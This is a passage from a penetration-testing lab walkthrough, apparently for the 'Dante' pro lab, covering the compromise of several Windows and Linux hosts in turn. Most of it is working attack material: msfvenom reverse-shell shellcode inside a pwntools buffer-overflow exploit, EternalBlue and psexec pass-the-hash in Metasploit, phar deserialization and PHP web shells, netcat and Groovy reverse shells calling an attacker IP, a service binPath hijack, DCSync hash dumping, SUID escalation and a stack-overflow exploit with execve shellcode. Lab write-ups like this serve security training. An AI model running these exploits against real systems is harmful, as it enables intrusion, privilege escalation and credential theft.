We've added a few bytes of 0x90 (NOPs) before the shellcode. NOPs are instructions that perform
no operation. This technique is known as a NOP sled and does nothing but pass execution to the
next instruction. This will help to stabilize our exploit in case the stack changes. Let's run the
updated exploit.



Immunity shows an exception. Let's view the stack by right clicking "ESP address" > "Follow in
Dump".

## Page 61

It can be seen that after 00 the stack is corrupted. We can also use mona to identify the bad
characters.


  !mona compare -f <path to bytearray.txt> -a <start address of bad characters>


The command requires the starting address of the bytearray on the stack. Let's place breakpoint
on the JMP ESP instruction and run the script.




Once the breakpoint hit, we see that the stack is pointing to the start of the bytearray, at the
address 0019FD54 .




We can now use mona to identify bad characters.

## Page 62

!mona compare -f <path to bytearray.txt> -a 0019FD54




Run the exploit again after removing \x00 from the bytearray.




The stack looks fine now but we still fail to get a reverse shell. Let's add the carriage return \x0d
and line feed \x0a to the bad characters list and regenerate the shellcode. These are the
common control characters that interrupt execution.


  msfvenom -p windows/shell_reverse_tcp LHOST=<your_local_ip> LPORT=9999 -b
  "\x00\x0a\x0d" -f python

## Page 63

The -b flag is used to specify bad characters. Paste the new shellcode into the script and edit it as
follows:


  from pwn import *
  import sys


  if len(sys.argv) < 3:
            print "Usage: {} ip port".format(sys.argv[0])
            sys.exit()


  ip = sys.argv[1]
  port = sys.argv[2]


  buf =    b""
  buf += b"\xbb\x39\xb3\xbd\xf3\xd9\xcb\xd9\x74\x24\xf4\x5a\x2b"
  buf += b"\xc9\xb1\x52\x31\x5a\x12\x83\xc2\x04\x03\x63\xbd\x5f"
  buf += b"\x06\x6f\x29\x1d\xe9\x8f\xaa\x42\x63\x6a\x9b\x42\x17"
  buf += b"\xff\x8c\x72\x53\xad\x20\xf8\x31\x45\xb2\x8c\x9d\x6a"
  buf += b"\x73\x3a\xf8\x45\x84\x17\x38\xc4\x06\x6a\x6d\x26\x36"
  buf += b"\xa5\x60\x27\x7f\xd8\x89\x75\x28\x96\x3c\x69\x5d\xe2"
  buf += b"\xfc\x02\x2d\xe2\x84\xf7\xe6\x05\xa4\xa6\x7d\x5c\x66"
  buf += b"\x49\x51\xd4\x2f\x51\xb6\xd1\xe6\xea\x0c\xad\xf8\x3a"
  buf += b"\x5d\x4e\x56\x03\x51\xbd\xa6\x44\x56\x5e\xdd\xbc\xa4"
  buf += b"\xe3\xe6\x7b\xd6\x3f\x62\x9f\x70\xcb\xd4\x7b\x80\x18"
  buf += b"\x82\x08\x8e\xd5\xc0\x56\x93\xe8\x05\xed\xaf\x61\xa8"
  buf += b"\x21\x26\x31\x8f\xe5\x62\xe1\xae\xbc\xce\x44\xce\xde"
  buf += b"\xb0\x39\x6a\x95\x5d\x2d\x07\xf4\x09\x82\x2a\x06\xca"
  buf += b"\x8c\x3d\x75\xf8\x13\x96\x11\xb0\xdc\x30\xe6\xb7\xf6"

## Page 64

buf += b"\x85\x78\x46\xf9\xf5\x51\x8d\xad\xa5\xc9\x24\xce\x2d"
  buf += b"\x09\xc8\x1b\xe1\x59\x66\xf4\x42\x09\xc6\xa4\x2a\x43"
  buf += b"\xc9\x9b\x4b\x6c\x03\xb4\xe6\x97\xc4\x7b\x5e\x76\x03"
  buf += b"\x14\x9d\x78\x0b\xeb\x28\x9e\x39\xe3\x7c\x09\xd6\x9a"
  buf += b"\x24\xc1\x47\x62\xf3\xac\x48\xe8\xf0\x51\x06\x19\x7c"
  buf += b"\x41\xff\xe9\xcb\x3b\x56\xf5\xe1\x53\x34\x64\x6e\xa3"
  buf += b"\x33\x95\x39\xf4\x14\x6b\x30\x90\x88\xd2\xea\x86\x50"
  buf += b"\x82\xd5\x02\x8f\x77\xdb\x8b\x42\xc3\xff\x9b\x9a\xcc"
  buf += b"\xbb\xcf\x72\x9b\x15\xb9\x34\x75\xd4\x13\xef\x2a\xbe"
  buf += b"\xf3\x76\x01\x01\x85\x76\x4c\xf7\x69\xc6\x39\x4e\x96"
  buf += b"\xe7\xad\x46\xef\x15\x4e\xa8\x3a\x9e\x7e\xe3\x66\xb7"
  buf += b"\x16\xaa\xf3\x85\x7a\x4d\x2e\xc9\x82\xce\xda\xb2\x70"
  buf += b"\xce\xaf\xb7\x3d\x48\x5c\xca\x2e\x3d\x62\x79\x4e\x14"


  payload = "A" * 1028 + "\x73\x6d\x47\x10" + "\x90" * 20 + buf + "C" * (500 -
  len(buf))


  r = remote(ip, port)
  r.recvuntil(':')
  r.sendline("Admin")
  r.recvuntil(':')
  r.sendline(payload)


After starting a listener on port 9999 and running the script again, a shell should be received.


  python bof.py 192.168.225.23 3333




Next, generate the shellcode again with our tun0 interface IP address.


  msfvenom -p windows/shell_reverse_tcp LHOST=<your_tun0_ip> LPORT=9999 -b
  "\x00\x0a\x0d" -f python


After updating the script and running it, a shell as nt authority\system is received on DANTE-
WS03 .

## Page 65

python bof.py 127.0.0.1 4444




The flag can be found on the administrator desktop.

## Page 66

That just blew my mind
Next, we can proceed to scan the host 172.16.1.20 .


  proxychains nmap -sT -sV -Pn -T5 172.16.1.20




Nmap reveals many open ports. The host has DNS, Kerberos and LDAP services running, which
indicates that we are looking at a domain controller.

Let's browse to port 80.

## Page 67

We notice that SMB is running and the host is Windows Server 2012 R2, which means that this
host is possibly vulnerable to the (unauthenticated) Eternal Blue exploit.

Let's first run check in order to validate the vulnerability by issuing the below commands.


  proxychains msfconsole
  use exploit/windows/smb/ms17_010_psexec
  set RHOSTS 172.16.1.20
  check




The output shows that the host is vulnerable. Let's run the exploit by issuing the below
commands.


  proxychains msfconsole
  use exploit/windows/smb/ms17_010_psexec
  set RHOSTS 172.16.1.20
  set payload windows/x64/meterpreter/reverse_tcp
  set LHOST tun0
  set LPORT 4444
  run

## Page 68

This is successful and a shell as nt authority\system is received on DANTE-DC01 . As SYSTEM,
we can enumerate the domain as the account is able to impersonate the computer account, which
is effectively a special type of domain user account.




An Excel spreadsheet is present on the desktop.

## Page 69

Download the file using meterpreter's download command.




On opening it, we see a list of potential usernames in column A. After unhiding column B, we also
see the password associated with the respective account. Let's make a note of this information
and move on.

## Page 70

mrb3n leaves his mark
Enumerating the users in the domain, we see there's a user called mrb3n . As this is a domain
controller net user enumerates the domain. Apart from the special DSRM account, a DC doesn't
have local users (the local administrator is promoted to the primary domain administrator after
installing ADDS).




Let's check the properties of this user. This reveals a flag.

## Page 71

Make a note of the password stored in the Comment field. Let's continue network enumeration.

## Page 72

They're grrrreat!
We can scan the host 172.16.1.37 next.


  proxychains nmap -sT -Pn -sV -T5 172.16.1.37




Nmap reveals that the host has two ports open. Let's browse to port 80.




We have a login page. Let's click on the Sign up now hyperlink.




Create an account and login to the application.

## Page 73

There are several features in the application. The Upload option allows us to upload images.




The Gallery page is empty. Let's upload a sample image using the Upload feature.




The application returns the message Uploaded . Now on the Gallery page, we see the uploaded
image.




We can delete the image as well. The Feedback page shows text revealing a specific extension
.bak .

## Page 74

It is possible that there are backup files lying around. Let's fuzz for .bak files using gobuster .


  gobuster dir -p socks5://127.0.0.1:1080 --url http://172.16.1.37/ -w
  /usr/share/wordlists/dirb/common.txt -x php.bak




There are two backup files present on the server. Let's download them.

## Page 75

proxychains curl http://172.16.1.37/feedback.php.bak -o feedbak.php.bak
  proxychains curl http://172.16.1.37/save.php.bak -o save.php.bak


The source code of the two files is below.

feedback.php.bak


  <?php


  include("auth.php");
  include("info.php");
  require_once 'save.php';


  if (!file_exists("uploads/$id")) {
           mkdir("uploads/$id", 0777, true);
  }


  $s = new Store();
  /// ToDo
  // Re create this function
  // Fix security bug
  <SNIP>
  ?>


save.php.bak


  <?php
  class Store
  {
       public function __destruct()
       {
           file_put_contents($this->filename, $this->contents, FILE_APPEND);
       }
  }


  ?>


We see that the file save.php.bak defines a class named Store . This class has a function
__destruct() , which gets invoked when an object is destructed or the script is stopped or
exited. This function then creates a file with the given content.

The file feedback.php.bak includes save.php and initializes an object with the Store()
function. The comments speak about a security bug. We already know that the file feedback.php
exists on the server. Let's check if the file save.php is present on the server.

## Page 76

The file exists. PHP supports a wrapper called phar:// , which can be used to provide a PHP
archive as an input to a file operation. This archive contains metadata in a serialized format. If a
file operation is performed on this archive, then the serialized contents will be unserialized, which
happens in the context of the application. With this information it is possible to obtain the code
execution on the server. Let's create a phar archive.

test.php


  <?php
  class Store {}
  $phar = new \Phar("shell.phar");
  $phar->startBuffering();
  $phar->addFromString("test.txt", "test");
  $phar->setStub("<?php __HALT_COMPILER(); ?>");


  $payload = new Store;
  $payload->filename = "/var/www/html/uploads/shell.php";
  $payload->contents = "<?php phpinfo();?>";
  $phar->setMetadata($payload);
  $phar->stopBuffering();
  ?>


The command below creates the shell.phar file.


  php test.php


Let's capture the file upload request in Burp Suite and rename the extension to .png or .jpg .

## Page 77

This is successful. Let's now delete the file using the phar:// wrapper.




The file deletion operation triggers the deserialization, which then invokes the __destruct()
function that creates the file shell.php on the server. We can now access the PHPInfo page at
/uploads/shell.php .

## Page 78

This validates the vulnerability. Let's modify the payload to obtain command execution on the
server.


  <?php
  class Store {}
  $phar = new \Phar("shell.phar");
  $phar->startBuffering();
  $phar->addFromString("test.txt", "test");
  $phar->setStub("<?php __HALT_COMPILER(); ?>");


  $payload = new Store;
  $payload->filename = "/var/www/html/uploads/test.php";
  $payload->contents = '<?php echo exec($_GET["cmd"]);?>';
  $phar->setMetadata($payload);
  $phar->stopBuffering();
  ?>


Let's upload the archive and delete it, which should create test.php on the server. We can now
execute commands on the server at /uploads/test.php .




The application is running as the user pericles . After copying our public key to the
authorized_keys file we can SSH to the server.

## Page 79

http://172.16.1.37/uploads/test.php?cmd=mkdir /home/pericles/.ssh
  http://172.16.1.37/uploads/test.php?cmd=echo -n '<url encoded id_rsa.pub
  key>'>/home/pericles/.ssh/authorized_keys


  proxychains ssh pericles@172.16.1.37




The flag can be found in the home folder.

## Page 80

Tick tock...
There doesn't seem to be anything useful in Pericles's home folder. We can enumerate the server
with common privilege escalation scripts such as LinEnum or LinPEAS.


  proxychains scp LinEnum.sh pericles@172.16.1.37:/tmp/linenum.sh
  bash /tmp/linenum.sh


We see a non default systemd timer which executed few seconds ago.




Let's view the details of the timer.




The OnCalender attribute reveals that the tmp_delete.service runs every minute. Let's view
the service details.

## Page 81

It runs the file /usr/bin/tmp_delete.sh and pericles has write access to this file. Assuming
that this service runs as root, we can modify /usr/bin/tmp_delete.sh and obtain root access.


  echo 'cp /bin/sh /home/pericles/sh && chmod u+s /home/pericles/sh' >
  /usr/bin/tmp_delete.sh


After a minute, we see that sh is created with suid bit set.




We can run the command below to get a root shell.


  /home/pericles/sh -p


Bash preserves the effective user ID (i.e. root) when the -p option is supplied at invocation, which
gives us a shell as root. The flag can be found in the /root folder.

## Page 82

Some people never learn
Next, let's scan the host 172.16.1.45 .


  proxychains nmap -sT -Pn -sV -T5 172.16.1.45




Nmap reveals that this host has several ports open, including Apache on port 80. Let's browse to
this.




XAMPP is running on port 80. Let's fuzz the server for files and folders that may be hosted using
gobuster .


  gobuster dir -p socks5://127.0.0.1:1080 --url http://172.16.1.35/ -w
  /usr/share/wordlist/dirb/big.txt

## Page 83

We see that the /elearning folder exists. Let's access it.

## Page 84

Searching online for known exploits related to the elearning keyword shows the below results.




The exploit matches the URL pattern /elearning . Checking the vendor homepage provided in
the exploit reveals the default credentials for the admin and teacher roles.




Let's navigate to /elearning/admin and login as admin.




This is successful. Next, navigate to Students page and click on the Add Student button.

## Page 85

Fill in all the fields and upload a PHP file with the contents below.

shell.php


  <?php echo exec($_GET["cmd"]);?>


We can now execute commands from the path /elearning/admin/uploads/shell.php .




We gain command execution as the local user leroy . It seems that we can't access our machine
IP from this host. Let's copy the nc.exe binary to our entry point machine 172.16.1.100 , and
download nc.exe to WS04 .


  scp /usr/share/windows-resources/binaries/nc.exe
  root@10.10.110.100:/var/www/html/nc.exe
  http://172.16.1.45/elearning/admin/uploads/shell.php?cmd=powershell wget
  172.16.1.100/nc.exe -o nc.exe


Next, stand up a listener on port 1234 on the host DANTE-WEB-NIX01 , and run the command
below.


  nc -lvnp 1234
  http://172.16.1.45/elearning/admin/uploads/shell.php?cmd=nc.exe -e cmd.exe 1234
  172.16.1.100


This failed, possibly due to the presence of Windows Defender on the system. We can use the C++
reverse shell promotheus.cpp to bypass it. Before compiling the exploit, change the IP address
and port in the code.

## Page 86

...
  else {
            char host[] = "10.10.14.2";
            int port = 1234;
            RunShell(host, port);
        }
  ...


Let's compile this file to an executable.


  i686-w64-mingw32-g++ prometheus.cpp -o prometheus.exe -lws2_32 -s -ffunction-
  sections -fdata-sections -Wno-write-strings -fno-exceptions -fmerge-all-
  constants -static-libstdc++ -static-libgcc


Repeat the steps above and execute prometheus.exe from the web shell.




This is successful and we have upgraded to a proper shell on the host WS04 . The flag can be
found in the leroy home directory.

## Page 87

Auto-fail
As with the .bash_history file in Linux machines, the PowerShell equivalent is enabled by
default starting with PowerShell v5 on Windows 10. This feature stores commands typed by the
user in a file, whose default location is:
$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt . Let's
check the contents of this file.




We see that the user leroy ran a PowerShell script with the Administrator credentials. Let's
reuse these credentials on the RDP service.


  proxychains rdesktop -u administrator -p KingOfTheMountain 172.16.1.45




This is successful, and we have gained admin access to WS04 . The flag is on the administrator
desktop.

## Page 88

Update the policy!
We can scan the host 172.16.1.101 next.


  proxychains nmap -sT -Pn -sV -T5 172.16.1.101




Nmap reveals that the host has several ports open, including FTP. Let's connect to it with the ftp
utility.




This reveals a FileZilla Server, version 0.9.60 beta . This doesn't seem to have any known
vulnerabilities. After installing FileZilla Server locally, we also confirm that the lockout policy isn't
enabled by default. From our earlier enumeration, we have a list of usernames and passwords.
Let's bruteforce the FTP service using hydra or Metasploit's ftp_login auxiliary module.


  proxychains msfconsole
  use auxiliary/scanner/ftp/ftp_login
  set PASS_FILE passwords.txt
  set USER_FILE users.txt
  set RHOSTS 172.16.1.101
  run

## Page 89

This identified valid credentials. We can login to FTP using dharding / WestminsterOrange5 .




There is an interesting file present on the FTP server.




Let's download it and view the contents.

## Page 90

Dido,
  I've had to change your account password due to some security issues we have
  recently become aware of


  It's similar to your FTP password, but with a different number (ie. not 5!)


  Come and see me in person to retrieve your password.


  thanks,
  James


The note says that the account password for dharding was changed to have a different number.
Let's create a simple wordlist containing WestminsterOrange0 to WestminsterOrange10 .


  for i in {0..10};do echo "WestminsterOrange$i" >> words.txt;done


Next, we can use CrackMapExec to bruteforce the Windows Remote Management (WinRM) login.


  apt-get install -y libssl-dev libffi-dev python-dev build-essential
  git clone --recursive https://github.com/byt3bl33d3r/CrackMapExec
  cd CrackMapExec
  python3 setup.py install
  proxychains cme winrm 172.16.1.101 -u dharding -p words.txt




CrackMapExec identified that the credentials dharding / WestminsterOrange10 are valid. Let's
login to the host using Evil-WinRM.


  proxychains evil-winrm -i 172.16.1.101 -u dharding -p WestminsterOrange10


This is successful and the flag can be found on the desktop.

## Page 91

Single or double quotes
Let's check for non-default software installed on the host.




There's an IObit folder present in Program Files (x86) . The History.txt reveals that the
version of the software 9.5 , which is found to be vulnerable to an Unquoted Service Path attack.




Let's verify the vulnerability by checking the service binary path of IObitSVC .

## Page 92

The BINARY_PATH_NAME isn't encapsulated in quotes. It is running as the SYSTEM account. We can
view the service permissions using the Sysinternals utility Accesschk. Upload the binary to the host
and issue the following command enumerate the permissions.


  .\accesschk64.exe /accepteula -ucqv IObitUnSvr




The user doesn't have privileges to interact with Service Control Manager in order to enumerate
the service permissions. Let's run winPEAS which also checks for permissions on services.

## Page 93

The tool shows we don't have permissions to modify any service. Let's try using Get-ServiceACL
PowerShell script.


  .\Get-ServiceAcl.ps1
  "IObitUnSvr" | Get-ServiceAcl | select -ExpandProperty Access




The ServiceRights shows that dharding can Start and Stop the service. It also shows that
the user can change the configuration of the service, as shown by the ChangeConfig right. This
validates the vulnerability. This can be exploited by updating the BINARY_PATH_NAME to an
arbitrary path.

Upload nc.exe to the host by using Evil-WinRM's upload option.


  upload nc.exe


Next, modify the binary path for the IObit service to spawn a reverse shell.


  sc.exe config IObitUnSvr binPath="cmd.exe /c C:/Users/dharding/Documents/nc.exe
  -e cmd.exe 10.10.14.2 3333"


Stand up a listener on port 3333 and issue the following commands.


  sc.exe stop IObitUnSvr
  sc.exe start IObitUnSvr


A shell as nt authority\system is received on DANTE-WS02 .

## Page 94

Note: the shell will die after 30 seconds due to the Windows Service Control Manager (SCM) timing
out the service start request, but this is enough time to get the flag on the administrator
desktop. We could spawn another shell or migrate to a different process if we wanted to get a
more stable shell.

## Page 95

An open goal
Scanning the host 172.16.1.5 reveals a number of ports. .


  proxychains nmap -sT -Pn -T5 -sV 172.16.1.5




Let's connect to FTP server with anonymous:anonymous credentials.




The flag can be found in the FTP directory.


  passive
  get flag.txt

## Page 96

SMB NULL sessions aren't enabled, so the Eternal Blue exploit doesn't work as we don't have valid
credentials for the machine. The host also has mountd service running. It is a Network File System
(NFS) that allows users to access files across a network and treat them as if they resided in a local
file directory. Let's enumerate mountable drives using showmount utility.


  apt install nfs-common
  proxychains showmount -e 172.16.1.5




There doesn't seem to be anything interesting on the NFS service. The flag suggests to check for
other hosts. Let's head back to DC01 and perform a ping sweep to identify if there are any other
interesting hosts on the 172.16.2.0/24 subnet.


  (for /L %a IN (1,1,254) DO ping /n 1 /w 1 172.16.2.%a) | find "Reply"




This identifies an additional host. Let's route the traffic to it.

## Page 97

It's getting hot in here
Metasploit can be used to scan the ports on 172.16.2.5 :


  use auxiliary/scanner/portscan/tcp
  set RHOSTS 172.16.2.5
  set THREADS 10
  run




The port scan reveals many ports. The host exposes DNS, Kerberos and LDAP services, which
indicates that the host is likely a domain controller.

Forward necessary ports to our attacking machine.


  meterpreter > portfwd add -L 127.0.0.1 -l 53 -p 53 -r 172.16.2.5
  meterpreter > portfwd add -L 127.0.0.1 -l 88 -p 88 -r 172.16.2.5


As we have list of usernames from previous enumeration, let's attempt to identify the valid
domain users using kerbrute.


  ./kerbrute_linux_amd64 userenum -d dante --dc 127.0.0.1 users.txt

## Page 98

This identified the jbercov user. We can now try to access the host over WinRM, as port 5985
was found to be open. We can attempt to perform a password spray with the previously gained
passwords.


  cme winrm 127.0.0.1 -u jbercov -p passwords.txt




However, this was not successful.

## Page 99

In an Active Directory environment, Kerberos pre-authentication is enabled on all user accounts
by default. This is a security feature that provides protection against password-guessing attacks. In
some cases, applications require this setting to be disabled for their service account (e.g. Alfresco).
Where pre-authentication for an account is not enforced, it a dummy authentication request to be
sent. The Key Distribution Center (KDC) on the Domain Controller will check the authentication
service request (AS-REQ), verify the user information and return an encrypted Ticket Granting
Ticket (TGT). The TGT contains material (the timestamp) that is encrypted with the NTLM hash of
the corresponding account. A hash can be derived from this, that can be subjected to an offline
brute force attack in order to recover the plaintext password.

Let's check if jbercov has the Do not require kerberos preauthentication property set by
using GetNPUsers script.


  GetNPUsers.py dante/jbercov -no-pass -dc-ip 127.0.0.1




After saving this to a file it can be cracked using John The Ripper, revealing the password
myspace7 .


  john tgt-hash --wordlist=rockyou.txt

## Page 100

Next, forward the WinRM port and login using this password.


  meterpreter > portfwd add -L 127.0.0.1 -l 5985 -p 5985 -r 172.16.2.5
  evil-winrm -i 127.0.0.1 -u jbercov -p myspace7


Shell access as jbercov is obtained on DANTE-DC02 . The flag can be found on the desktop.

## Page 101

One misconfig to rule them all
Bloodhound can be used to enumerate and visualise an Active Directory environment, in order to
identify possible attack chains that would allow us to elevate our domain privileges. Active
Directory contains objects such as user and computer accounts, groups and other data.
Sometimes, due to misconfigurations or overly privileged accounts, it is possible to leverage
object-to-object control in an attack chain that allows us to derive domain admin privileges.

The SharpHound collector can be used to collect data from Active Directory. We can then ingest
this data in BloodHound , in order to visualise any available attack paths. First, upload
SharpHound.ps1 to the host using the upload command.


  upload SharpHound.ps1


Issue the below command to import the module.


  import-module .\SharpHound.ps1


SharpHound supports a number of different collection methods for enumerating different aspects
of Active Directory. Let's run it using All collection method, which includes all methods apart
from GPOLocalGroup.


  Invoke-BloodHound -CollectionMethod All


This creates a zip file in the current working directory.




Download the file so we can import the data for ingestion by BloodHound.


  download 20200811054926_BloodHound.zip


BloodHound can be installed using the following commands.

## Page 102

sudo apt install bloodhound
  sudo apt-get install neo4j


Issue the below commands to start the Neo4j service and run BloodHound.


  neo4j console start
  bloodhound


Login to BloodHound using the default credentials neo4j / neo4j , and drop the zip file into the
application for analysis.




BloodHound provides an overview of the users, computers, groups, sessions and ACLs in the
domain. Data consists of Nodes that represent principals and other objects in Active Directory,
and Edges, which are links representing some form of object-to-object control or privileges. On
the Queries tab, we can find some common inbuilt Cipher queries. Click on Find Principals
with DCSync Rights . We note that node JBERCOV@DANTE.ADMIN is connected with the
DANTE.ADMIN node, via the GetChangesAll edge.




Right-click on the edge and then click Help , in order to display the attack overview and abuse
information. We see that jbercov is capable of dumping password hashes from the Domain
Controller by using a DCSync attack.

## Page 103

Impacket's secretsdump.py can be used to perform this attack.

This script cab extract the NTLM hashes for all domain users, using the replication privileges. Run
the command below to dump the password hash of the primary domain administrator.


  secretsdump.py dante/jbercov@127.0.0.1 -just-dc-user Administrator




Having successfully extracted the hash of the administrator, we can perform a Pass The Hass
attack using metasploit. First, let's forward the necessary ports in our meterpreter session.


  meterpreter > portfwd add -L 127.0.0.1 -l 445 -p 445 -r 172.16.2.5
  meterpreter > portfwd add -L 127.0.0.1 -l 139 -p 139 -r 172.16.2.5


We can now run the commands below to spawn a shell as SYSTEM.

## Page 104

use exploit/windows/smb/psexec
  set rhosts 127.0.0.1
  set smbuser administrator
  set smbpass 4c827b7074e99eefd49d05872185f7f8
  set payload windows/meterpreter/reverse_tcp
  set lhost tun0
  set lport 5555
  run


A shell as nt authority\system is opened on DANTE-ADMIN-DC02 .




The flag can be found on the administrator desktop.

## Page 105

Very well, sir
Enumerating DANTE-ADMIN-DC02 reveals the file Jenkins.bat in the administrator's Documents
folder.




This file reveals credentials for a Jenkins server. Add them to our notes and move on.

Let's scan the 172.16.1.19 host.


  proxychains nmap -Pn -sT -sV -T5 172.16.1.19




Browsing to port 80 doesn't show anything interesting.

## Page 106

Port 8080 reveals a Jenkins instance.




Let's login to Jenkins with the credentials Admin_129834765 / SamsungOctober102030 .




This is successful and we can gain the flag after clicking the FLAG_HERE job description.

## Page 107

We're going in circles
Jenkins features a Groovy script console, which allows running arbitrary Groovy scripts within the
Jenkins master or agent runtimes. As we've obtained admin access to the Jenkins server, we can
access the Script Console by navigating to "Manage Jenkins" > "Script Console". This is also at
the well-known path /script . This allows us to execute arbitrary code on the host itself, which
we can use to gain a reverse shell.

Let's stand up a listener on port 8888 and input the following into the script console window.


  String host="10.10.14.2";
  int port=8888;
  String cmd="/bin/bash";
  Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();Socket
  s=new Socket(host,port);InputStream
  pi=p.getInputStream(),pe=p.getErrorStream(), si=s.getInputStream();OutputStream
  po=p.getOutputStream(),so=s.getOutputStream();while(!s.isClosed())
  {while(pi.available()>0)so.write(pi.read());while(pe.available()>0)so.write(pe.
  read());while(si.available()>0)po.write(si.read());so.flush();po.flush();Thread
  .sleep(50);try {p.exitValue();break;}catch (Exception e)
  {}};p.destroy();s.close();




A shell as jenkins obtained on DANTE-NIX07 . Let's monitor running processes using pspy.




This shows that the root user is logging into MySQL as ian , and password is being passed on the
command line. Let's switch to the ian user.

## Page 108

ian user is part of disk group. This group gives full access to any block devices contained within
/dev/ . Let's check the mounted disks.


  cat /proc/self/mounts|grep 'sda'




The root file system is mounted on /dev/sda5 , and the disk group has full read and write
privileges to it. Let's use debugfs to enumerate the entire disk with root-level privileges.


  debugfs /dev/sda5




The flag can be obtained from the root directory.

## Page 109

My cup runneth over
Let's interact with the session on DANTE-ADMIN-DC02 and perform a ping sweep to identify
additional hosts.


  (for /L %a IN (1,1,254) DO ping /n 1 /w 1 172.16.2.%a) | find "Reply"




This reveals a host that is reachable from DANTE-ADMIN-DC02 . Let's route the traffic to the
identified host.


  meterpreter > run autoroute -s 172.16.2.0/24
  meterpreter > bg


We can now run the portscan/nmap auxiliary scanner module against 172.16.2.101 .


  use auxiliary/scanner/portscan/nmap
  set rhosts 172.16.2.101
  set threads 20
  run




The port scan reveals that the host has port 22 (SSH) open. Let's forward the port to our machine.


  meterpreter > portfwd add -L 127.0.0.1 -l 7778 -p 22 -r 172.16.2.101


We can now attempt an online brute force attack against the SSH service using the previously
obtained credentials. Hydra can be used to bruteforce services like SSH, FTP and HTTP.

## Page 110

hydra -L users.txt -P passwords.txt ssh://127.0.0.1:7778




The credentials julian / manchesterunited are reported as valid, which we use to get an SSH
shell on DANTE-ADMIN-NIX05 as julian .




Enumerating the host for setuid binaries, we see a readfile file in /usr/sbin , which is owned
by root .


  find / -perms -4000 2>/dev/null




Running the binary displays usage instructions.

## Page 111

Let's try to read some files using this binary.




It doesn't seem to be working. Let's copy the binary to our machine for further analysis.


  scp -P 7778 julian@127.0.0.1:/usr/sbin/readfile .


Open the binary in ghidra.




Looking at the main function, we see that the binary checks if an argument is provided. It then
sets the real, effective and saved user or group ID to the root user. We also see that the
vulnerable strcpy() function is used, which copies user input param_2 to the local_58 buffer
that is 80 bytes in length. This results in a buffer overflow if user input is more than 80 bytes, and
can be leveraged to obtain root access on the host.

The host also has gdb installed. Let's use it to open the readfile binary.


  gdb readfile

## Page 112

gdb also has the peda plugin configured, which has many useful features. Further information on
it can be found here. Let's check for enabled security features using checksec .




NX and CANARY are disabled, which means the stack is executable and stack cookies to detect
overflows are not present on the stack.

ASLR (Address Space Layout Randomization) randomizes the base of the libraries (libc) so that the
memory address of libc functions changes on each run. ASLR is set to 0, which means the
addresses of the stack stay the same.

PIE (Positional Independent Executable) is enabled and it is like ASLR. It randomizes the base
address but in this case for the binary itself. This makes it difficult for us to use gadgets or
functions in the binary.

RELRO (Relocation Read-Only) is another technique to mitigate ROP (Return Oriented
Programming) attacks by making the GOT (Global Offset Table) read-only.

As the stack is executable, there's no need to use gadgets or functions from the binary, and
overwriting GOT entries is also not required. PIE and RELRO can be ignored in our case.

Let's create pattern of 100 characters in order to identify the offset.

## Page 113

Next, run the binary with the pattern:


  gdb-peda$ r 'AAA%AAsAABAA$AAnAACAA-AA(AADAA;AA)AAEAAaAA0AAFAAbAA1AAGAA<SNIP>'


The binary crashes, which we observe in gdb.




Let's identify the offset using the pattern_search option.




The offset found from the pattern search is 88 . Run the binary again with the pattern below, to
see if we can control the flow.


  gdb-peda$ r $(python2 -c 'print "A"*88+"B"*8')


The stack pointer is now filled with B's which means we are able to control the flow of execution.




We can replace Bs with an address pointing to the location of our shellcode. The 64-bit shellcode
to call /bin/sh can be taken from here. Run the binary again with the pattern below.

## Page 114

gdb-peda$ r $(python2 -c 'print
  "\x31\xc0\x48\xbb\xd1\x9d\x96\x91\xd0\x8c\x97\xff\x48\xf7\xdb\x53\x54\x5f\x99\x
  52\x57\x54\x5e\xb0\x3b\x0f\x05" + "A"*(88-27) + "B"*6')


In gdb, to find memory contents at a given address requires a specified format. x represents the
hex format. Let's examine 120 bytes of stack memory by issuing the command below.


  x/120x $rsp


The shellcode isn't visible. We can view the previous memory contents by subtracting RSP with 200
bytes.


  x/120x $rsp-200




The shellcode is present in the second octet in the memory representation. The very next address
is 0x7fffffffe378 . We can calculate the shellcode address by removing 8 bytes from the next
address, 0x7fffffffe370 .

Let's replace the Bs with this address.


  gdb-peda$ r $(python2 -c 'print
  "\x31\xc0\x48\xbb\xd1\x9d\x96\x91\xd0\x8c\x97\xff\x48\xf7\xdb\x53\x54\x5f\x99\x
  52\x57\x54\x5e\xb0\x3b\x0f\x05" + "A"*(88-27) + "\x70\xe3\xff\xff\xff\x7f"')


The address follows the little endian format.

## Page 115

This is successful, but the shell returns as julian . This is because gdb doesn't elevate privileges
when debugging a binary. Let's run the exploit outside of gdb.




As gdb stores environment variables on the stack, the address of the shellcode is different outside
of gdb. The correct address can be achieved by bruteforcing the last two bytes in the address but
that's not reliable.

We can perform the same attack by storing our shellcode in the env variable, and can then point
the stack to the address of this variable.


  export SHELLCODE=`python2 -c 'print
  "\x31\xc0\x48\xbb\xd1\x9d\x96\x91\xd0\x8c\x97\xff\x48\xf7\xdb\x53\x54\x5f\x99\x
  52\x57\x54\x5e\xb0\x3b\x0f\x05"'`


The address of the SHELLCODE variable can be obtained with the code below.


  #include <stdio.h>
  #include <stdlib.h>

## Page 116

#include <string.h>


  int main(int argc, char *argv[]) {
      char *ptr;


      if(argc < 3) {
          printf("Usage: %s <environment variable> <target program name>\n",
  argv[0]);
          exit(0);
      }
      ptr = getenv(argv[1]); /* get env var location */
      ptr += (strlen(argv[0]) - strlen(argv[2]))*2; /* adjust for program name */
      printf("%s will be at %p\n", argv[1], ptr);
  }


It accepts two arguments and obtains the SHELLCODE variable address using a getenv() call.
Let's compile the code.


  gcc getenv.c -o getenv
  chmod +x getenv


We can now obtain the address by issuing the command. This address varies from binary to
binary.


  ./getenv SHELLCODE /usr/sbin/readfile




A root shell can be obtained by running the final exploit.


  /usr/sbin/readfile $(python2 -c 'print "A"*88+"\x52\xe7\xff\xff\xff\x7f"')

## Page 117

The flag can be found in the root folder.

## Page 118

What do we have here?!
Let's now look for other hosts that are reachable from DANTE-ADMIN-NIX05 .


  for i in {1..255} ;do (ping -c 1 172.16.2.$i | grep "bytes from"|cut -d ' ' -
  f4|tr -d ':' &);done




We see a new host 172.16.2.6 that we haven't came across before. Let's do a port scan on this
host. This can be done either by uploading a static Nmap binary to the host, or with a simple bash
one-liner.


  for p in {1..65535}; do(echo >/dev/tcp/localhost/$p) >/dev/null 2>&1 && echo
  "$p open"; done




This shows that the host has SSH available. Let's reuse the credentials of the user julian .

## Page 119

This is successful and we obtain shell on DANTE-ADMIN-NIX06 . The flag can be found on the
desktop.




There's also a SQL file present on the desktop.



